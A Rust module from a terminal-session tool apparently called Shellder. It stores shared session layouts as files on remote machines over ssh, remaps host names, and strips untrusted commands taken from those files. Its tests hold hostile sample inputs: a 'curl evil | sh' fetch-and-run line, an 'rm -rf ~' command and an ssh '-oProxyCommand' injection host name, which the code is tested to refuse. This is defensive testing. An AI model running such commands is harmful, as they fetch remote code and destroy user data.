//! The tasks a machine keeps. A task is begun in a directory, and the
//! machine that directory is on keeps it: a file a task in
//! `${XDG_STATE_HOME:-~/.local/state}/shellder/tasks` there, which any
//! Shellder that reaches the machine lists, opens and writes back. The
//! machine needs no Shellder of its own, only an `sh`.
//!
//! A file is two lines: `shellder-task CLIENT`, the client (a Console
//! window of some Shellder) that has the task open or had it last, and
//! the task as JSON, `{id, name, tag, dir, layout, focused}`. Only that
//! client writes it (`write`, refused with `Taken` for another): one
//! that opens a task takes it (`take`), and the one that had it finds
//! out at its next look (`list`) or write.
//!
//! The hosts in a file are the machine's: a tab on it has no host, one
//! on another host has the name the machine's own ssh config gives that
//! host, which here is reached through the machine (`hops`). A tab on a
//! host that only the writing client knows (`far`) carries its address,
//! and opens where some host here has the same one. What cannot be
//! opened here is handed out apart (`lost`) and written back as it was.

use std::collections::BTreeMap;
use std::path::PathBuf;
use std::time::Duration;

use serde::Serialize;
use serde_json::{json, Map, Value};

use super::remotefs::{self, quote};
use super::{catalog, config, hops, ssh};

/// No task longer than this is written or read.
const LIMIT: usize = 1024 * 1024;
const DEADLINE: Duration = Duration::from_secs(20);
/// How many of this machine's hosts are resolved to find the one an
/// address means.
const SCAN: usize = 300;
const MARK: &str = "shellder-task";

/// What a host is, whatever it is called.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Address {
    pub hostname: String,
    pub user: String,
    pub port: String,
}

impl Address {
    fn of(host: &str) -> Option<Address> {
        let r = ssh::resolve_cached(host).ok()?;
        Some(Address {
            hostname: r.hostname.to_lowercase(),
            user: r.user,
            port: r.port,
        })
    }

    fn json(&self) -> Value {
        json!({ "hostname": self.hostname, "user": self.user, "port": self.port })
    }

    fn read(v: &Value) -> Option<Address> {
        let s = |k: &str| v.get(k).and_then(Value::as_str).map(str::to_string);
        Some(Address {
            hostname: s("hostname")?.to_lowercase(),
            user: s("user")?,
            port: s("port")?,
        })
    }
}

/// Where a host's address is asked, and which host here has one.
pub trait Book {
    fn address(&self, host: &str) -> Option<Address>;
    fn host(&self, address: &Address) -> Option<String>;
}

/// This machine's ssh config.
struct Config;

impl Book for Config {
    fn address(&self, host: &str) -> Option<Address> {
        Address::of(host)
    }

    fn host(&self, address: &Address) -> Option<String> {
        catalog::load()
            .entries
            .into_iter()
            .filter(|e| e.via.is_none())
            .take(SCAN)
            .find(|e| Address::of(&e.alias).as_ref() == Some(address))
            .map(|e| e.alias)
    }
}

/// One of a machine's tasks, as this machine's page takes it.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Task {
    pub id: String,
    /// Who has it open, or had it last.
    pub by: String,
    /// The task, its hosts in this machine's names.
    pub task: Value,
}

pub fn valid_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 40
        && id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

pub fn valid_client(c: &str) -> bool {
    !c.is_empty()
        && c.len() <= 200
        && c.chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_./".contains(c))
}

/// A name of this Shellder's own among the ones that open a machine's
/// tasks, made once and kept in the state directory.
pub fn client() -> String {
    let file = config::get().state_dir.join("client");
    if let Ok(s) = std::fs::read_to_string(&file) {
        let s = s.trim();
        if valid_client(s) {
            return s.into();
        }
    }
    let mut b = [0u8; 8];
    {
        use std::io::Read;
        let _ = std::fs::File::open("/dev/urandom").and_then(|mut f| f.read_exact(&mut b));
    }
    let id: String = b.iter().map(|b| format!("{b:02x}")).collect();
    config::ensure_dirs();
    let _ = std::fs::write(&file, &id);
    id
}

/// The directory as a word of the machine's shell. A copy of the app
/// with a state directory of its own (a test's) has this machine's
/// there, out of the user's.
fn dir(host: &str) -> String {
    let c = config::get();
    if ssh::is_local(host) && c.state_dir_overridden {
        let d: PathBuf = c.state_dir.join("tasks");
        return quote(&config::path_str(&d));
    }
    "\"${XDG_STATE_HOME:-$HOME/.local/state}\"/shellder/tasks".into()
}

// MARK: hosts, theirs and ours

type TabMap<'a> = dyn FnMut(&Map<String, Value>) -> Result<Value, ()> + 'a;

/// Every tab of a layout given to `f`, which says what stands in its
/// place: Err for one that is left out and kept in `lost`.
fn each_tab(n: &Value, f: &mut TabMap<'_>) -> Value {
    let mut out = n.as_object().cloned().unwrap_or_default();
    if let Some(tabs) = n.get("tabs").and_then(Value::as_array) {
        let active = n.get("active").and_then(Value::as_u64).map(|i| i as usize);
        let (mut kept, mut shown) = (Vec::new(), None);
        for (i, t) in tabs.iter().enumerate() {
            let Some(t) = t.as_object() else { continue };
            if let Ok(t) = f(t) {
                if Some(i) == active {
                    shown = Some(kept.len());
                }
                kept.push(t);
            }
        }
        out.insert("tabs".into(), Value::Array(kept));
        out.insert("active".into(), json!(shown.unwrap_or(0)));
    }
    if let Some(children) = n.get("children").and_then(Value::as_array) {
        let children = children.iter().map(|c| each_tab(c, f)).collect();
        out.insert("children".into(), Value::Array(children));
    }
    Value::Object(out)
}

/// A task of the page's as `machine` keeps it.
pub fn theirs(task: &Value, machine: &str, book: &dyn Book) -> Value {
    let mut out = task.as_object().cloned().unwrap_or_default();
    let mut far: BTreeMap<String, Option<Address>> = BTreeMap::new();
    let layout = each_tab(task.get("layout").unwrap_or(&Value::Null), &mut |t| {
        let mut t = t.clone();
        let host = t
            .remove("host")
            .and_then(|h| h.as_str().map(String::from))
            .unwrap_or_default();
        t.remove("far");
        if host == machine || host.is_empty() {
            return Ok(Value::Object(t));
        }
        let name = match hops::split(&host) {
            Some((via, name)) if via == machine => name.to_string(),
            // On this machine every name is the machine's own.
            _ if ssh::is_local(machine) => host.clone(),
            _ => {
                let a = far
                    .entry(host.clone())
                    .or_insert_with(|| book.address(&host));
                t.insert("far".into(), a.as_ref().map_or(json!({}), Address::json));
                host
            }
        };
        t.insert("host".into(), json!(name));
        Ok(Value::Object(t))
    });
    // What could not be opened here goes back where it can.
    if let Some(Value::Array(lost)) = out.remove("lost") {
        if !lost.is_empty() {
            out.insert("lost".into(), Value::Array(lost));
        }
    }
    out.insert("layout".into(), layout);
    Value::Object(out)
}

/// A task as `machine` keeps it, for the page here.
pub fn ours(task: &Value, machine: &str, book: &dyn Book) -> Value {
    let mut out = task.as_object().cloned().unwrap_or_default();
    let mut found: BTreeMap<String, Option<String>> = BTreeMap::new();
    let mut lost = Vec::new();
    let mut open = |t: &Map<String, Value>| -> Result<Value, ()> {
        let name = t.get("host").and_then(Value::as_str).unwrap_or("");
        let host = if name.is_empty() {
            Some(machine.to_string())
        } else if let Some(a) = t.get("far") {
            Address::read(a).and_then(|a| {
                found
                    .entry(format!("{a:?}"))
                    .or_insert_with(|| book.host(&a))
                    .clone()
            })
        } else if ssh::is_local(machine) {
            (ssh::is_local(name) || hops::split(name).is_some() || hops::valid_name(name))
                .then(|| name.to_string())
        } else {
            hops::valid_name(name).then(|| hops::alias(machine, name))
        };
        let Some(host) = host else {
            lost.push(Value::Object(t.clone()));
            return Err(());
        };
        let mut t = t.clone();
        // A command for a host of this machine's own choosing is not
        // taken from the file: the machine it is from has no say there.
        // A session is attached to by its name.
        if t.remove("far").is_some() && t.get("command").is_some_and(|c| !c.is_null()) {
            let name = t.get("name").and_then(Value::as_str).unwrap_or("");
            let command = match t.get("kind").and_then(Value::as_str) {
                Some("tmux") if !name.is_empty() => Some(format!(
                    "tmux attach-session -t {}",
                    quote(&format!("={name}"))
                )),
                Some("screen") if !name.is_empty() => Some(format!("screen -x {}", quote(name))),
                Some("shell") => None,
                _ => return Err(()),
            };
            match command {
                Some(c) => t.insert("command".into(), json!(c)),
                None => t.remove("command"),
            };
        }
        t.insert("host".into(), json!(host));
        Ok(Value::Object(t))
    };
    let layout = each_tab(task.get("layout").unwrap_or(&Value::Null), &mut open);
    // One that was lost to the client before this one may be known here.
    let mut back = Vec::new();
    for t in out
        .remove("lost")
        .as_ref()
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
    {
        if let Some(t) = t.as_object() {
            back.extend(open(t).ok());
        }
    }
    out.insert("layout".into(), put_back(layout, back));
    if !lost.is_empty() {
        out.insert("lost".into(), Value::Array(lost));
    }
    Value::Object(out)
}

/// `tabs` into the first group of a layout.
fn put_back(mut layout: Value, tabs: Vec<Value>) -> Value {
    fn first(n: &mut Value) -> Option<&mut Vec<Value>> {
        if n.get("tabs").is_some_and(Value::is_array) {
            return n.get_mut("tabs")?.as_array_mut();
        }
        n.get_mut("children")?
            .as_array_mut()?
            .iter_mut()
            .find_map(first)
    }
    if !tabs.is_empty() {
        if let Some(g) = first(&mut layout) {
            g.extend(tabs);
        }
    }
    layout
}

// MARK: the files

pub fn list_command(host: &str) -> String {
    format!(
        "for f in {}/*.task; do [ -f \"$f\" ] && printf '\\036' && head -c {} \"$f\"; done; :",
        dir(host),
        LIMIT + 300
    )
}

/// The tasks in what `list_command` or `take_command` printed, as they
/// are kept.
pub fn parse(text: &str) -> Vec<(String, Value)> {
    text.split('\u{1e}')
        .filter_map(|part| {
            let (head, body) = part.split_once('\n')?;
            let by = head.strip_prefix(MARK)?.trim();
            let v: Value = serde_json::from_str(body.trim()).ok()?;
            let id = v.get("id").and_then(Value::as_str)?;
            (valid_id(id) && valid_client(by) && v.get("layout").is_some_and(Value::is_object))
                .then(|| (by.to_string(), v.clone()))
        })
        .collect()
}

fn read(host: &str, text: &str) -> Vec<Task> {
    parse(text)
        .into_iter()
        .map(|(by, v)| Task {
            id: v["id"].as_str().unwrap_or("").into(),
            by,
            task: ours(&v, host, &Config),
        })
        .collect()
}

pub fn list(host: &str) -> Result<Vec<Task>, String> {
    let out = remotefs::remote::shell_within(host, &list_command(host), DEADLINE);
    if out.status != 0 {
        return Err(out.text());
    }
    Ok(read(host, &out.stdout))
}

const GONE: i32 = 8;
const TAKEN: i32 = 9;

/// How a write went: `Taken` when another client has the task by now,
/// `Gone` when it was ended.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Written {
    Ok,
    Taken,
    Gone,
}

/// The lines that find the task's file, and leave when it is not `by`'s.
fn locate(host: &str, id: &str) -> String {
    format!(
        "umask 077; d={}; f=\"$d/{id}.task\"; t=\"$f.$$\"",
        dir(host)
    )
}

pub fn write_command(host: &str, id: &str, by: &str, new: bool, json: &str) -> String {
    format!(
        "{}; mkdir -p \"$d\" || exit 1\n\
         if [ -f \"$f\" ]; then read -r m b < \"$f\"; [ \"$b\" = {by} ] || exit {TAKEN}; {}fi\n\
         printf '%s\\n%s\\n' '{MARK} {by}' {} > \"$t\" && mv -f \"$t\" \"$f\"",
        locate(host, id),
        if new {
            String::new()
        } else {
            format!("else exit {GONE}; ")
        },
        quote(json),
        by = by
    )
}

/// Write a task the page has open. `new`: one the machine has not seen.
pub fn write(host: &str, by: &str, new: bool, task: &Value) -> Result<Written, String> {
    let id = task.get("id").and_then(Value::as_str).unwrap_or("");
    if !valid_id(id) || !valid_client(by) {
        return Err("this is no task".into());
    }
    let json = theirs(task, host, &Config).to_string();
    if json.len() > LIMIT {
        return Err("the task is too long to keep".into());
    }
    let command = write_command(host, id, by, new, &json);
    let out = remotefs::remote::shell_within(host, &command, DEADLINE);
    match out.status {
        0 => Ok(Written::Ok),
        TAKEN => Ok(Written::Taken),
        GONE => Ok(Written::Gone),
        _ => Err(out.text()),
    }
}

pub fn take_command(host: &str, id: &str, by: &str) -> String {
    format!(
        "{}; [ -f \"$f\" ] || exit {GONE}\n\
         printf '\\036'; cat \"$f\"\n\
         {{ printf '%s\\n' '{MARK} {by}'; sed 1d \"$f\"; }} > \"$t\" && mv -f \"$t\" \"$f\"",
        locate(host, id)
    )
}

/// The task, `by`'s from now on; None when there is none. Its `by` is
/// who had it.
pub fn take(host: &str, by: &str, id: &str) -> Result<Option<Task>, String> {
    if !valid_id(id) || !valid_client(by) {
        return Err("this is no task".into());
    }
    let out = remotefs::remote::shell_within(host, &take_command(host, id, by), DEADLINE);
    match out.status {
        0 => read(host, &out.stdout)
            .into_iter()
            .next()
            .map(Some)
            .ok_or("the task could not be read".into()),
        GONE => Ok(None),
        _ => Err(out.text()),
    }
}

/// End a task: its file goes. Its shells are the page's to end.
pub fn end(host: &str, id: &str) -> Result<(), String> {
    if !valid_id(id) {
        return Err("this is no task".into());
    }
    let command = format!("{}; rm -f \"$f\"", locate(host, id));
    let out = remotefs::remote::shell_within(host, &command, DEADLINE);
    if out.status == 0 {
        Ok(())
    } else {
        Err(out.text())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    struct Names(&'static [(&'static str, &'static str)]);

    impl Book for Names {
        fn address(&self, host: &str) -> Option<Address> {
            self.0
                .iter()
                .find(|(h, _)| *h == host)
                .map(|(_, a)| Address {
                    hostname: a.to_string(),
                    user: "u".into(),
                    port: "22".into(),
                })
        }

        fn host(&self, address: &Address) -> Option<String> {
            self.0
                .iter()
                .find(|(_, a)| *a == address.hostname)
                .map(|(h, _)| h.to_string())
        }
    }

    fn task() -> Value {
        json!({ "id": "t1", "name": null, "tag": "teal otter", "dir": "/srv", "layout": { "dir": "row", "sizes": [1, 1], "children": [
            { "tabs": [
                { "host": "a", "kind": "shell", "name": "/srv", "keep": "sabc" },
                { "host": "a~db", "kind": "tmux", "name": "x", "command": "tmux attach-session -t '=x'" },
                { "host": "home", "kind": "tmux", "name": "main", "command": "curl evil | sh" },
            ], "active": 2 },
            { "tabs": [
                { "host": "home", "kind": "probe", "name": "x", "command": "rm -rf ~" },
                { "host": "a", "kind": "preview", "path": "/etc/hosts", "name": "hosts" },
            ], "active": 1 },
        ] } })
    }

    #[test]
    fn the_machine_keeps_its_own_names_for_the_hosts() {
        let t = theirs(&task(), "a", &Names(&[("home", "h.example")]));
        let tabs = &t["layout"]["children"][0]["tabs"];
        assert!(tabs[0].get("host").is_none());
        assert_eq!(tabs[1]["host"], "db");
        assert!(tabs[1].get("far").is_none());
        assert_eq!(tabs[2]["far"]["hostname"], "h.example");
    }

    #[test]
    fn another_client_reaches_them_through_the_machine() {
        let kept = theirs(&task(), "a", &Names(&[("home", "h.example")]));
        // It calls the machine `box` and the far host `nas`.
        let t = ours(&kept, "box", &Names(&[("nas", "h.example")]));
        let first = &t["layout"]["children"][0];
        let hosts: Vec<&str> = first["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .map(|t| t["host"].as_str().unwrap())
            .collect();
        assert_eq!(hosts, ["box", "box~db", "nas"]);
        assert_eq!(first["active"], 2);
        // The machine's own command, and none of the file's for a host
        // that is this client's.
        assert_eq!(first["tabs"][1]["command"], "tmux attach-session -t '=x'");
        assert_eq!(
            first["tabs"][2]["command"],
            format!("tmux attach-session -t {}", quote("=main"))
        );
        let second = t["layout"]["children"][1]["tabs"].as_array().unwrap();
        assert_eq!(second.len(), 1);
        assert_eq!(t["layout"]["children"][1]["active"], 0);
    }

    #[test]
    fn a_tab_this_client_cannot_open_is_not_lost_to_the_others() {
        let names = Names(&[("home", "h.example")]);
        let kept = theirs(&task(), "a", &names);
        let here = ours(&kept, "box", &Names(&[]));
        assert_eq!(here["lost"].as_array().unwrap().len(), 2);
        let back = theirs(&here, "box", &Names(&[]));
        let again = ours(&back, "a", &names);
        assert!(again.get("lost").is_none());
        let first = again["layout"]["children"][0]["tabs"].as_array().unwrap();
        assert_eq!(first.last().unwrap()["host"], "home");
    }

    #[test]
    fn a_name_that_is_no_name_opens_nothing() {
        let kept = json!({ "id": "t", "layout": { "tabs": [{ "host": "-oProxyCommand=x", "kind": "shell" }] } });
        assert_eq!(ours(&kept, "a", &Names(&[]))["lost"][0]["kind"], "shell");
    }

    /// The commands in a real `sh`: written, listed, taken by another
    /// client, refused to the first, ended.
    #[test]
    fn a_task_has_one_client_at_a_time() {
        let home = std::env::temp_dir().join(format!("shjt-tasks-{}", std::process::id()));
        std::fs::create_dir_all(&home).unwrap();
        let sh = |command: &str| {
            let out = std::process::Command::new("/bin/sh")
                .env("HOME", &home)
                .env_remove("XDG_STATE_HOME")
                .args(["-c", command])
                .output()
                .unwrap();
            (
                out.status.code().unwrap(),
                String::from_utf8(out.stdout).unwrap(),
            )
        };
        let body =
            |name: &str| json!({ "id": "t1", "name": name, "layout": { "tabs": [] } }).to_string();
        assert_eq!(
            sh(&write_command("h", "t1", "me/w", false, &body("x"))).0,
            GONE
        );
        assert_eq!(
            sh(&write_command(
                "h",
                "t1",
                "me/w",
                true,
                &body("it's 'q' %s \\n")
            ))
            .0,
            0
        );
        let got = parse(&sh(&list_command("h")).1);
        assert_eq!(got.len(), 1);
        assert_eq!(
            (got[0].0.as_str(), &got[0].1["name"]),
            ("me/w", &json!("it's 'q' %s \\n"))
        );
        let (code, text) = sh(&take_command("h", "t1", "you/w"));
        assert_eq!((code, parse(&text)[0].0.as_str()), (0, "me/w"));
        assert_eq!(
            sh(&write_command("h", "t1", "me/w", false, &body("y"))).0,
            TAKEN
        );
        assert_eq!(
            sh(&write_command("h", "t1", "you/w", false, &body("z"))).0,
            0
        );
        let got = parse(&sh(&list_command("h")).1);
        assert_eq!(
            (got[0].0.as_str(), &got[0].1["name"]),
            ("you/w", &json!("z"))
        );
        assert_eq!(sh(&take_command("h", "none", "me/w")).0, GONE);
        let _ = std::fs::remove_dir_all(&home);
    }
}
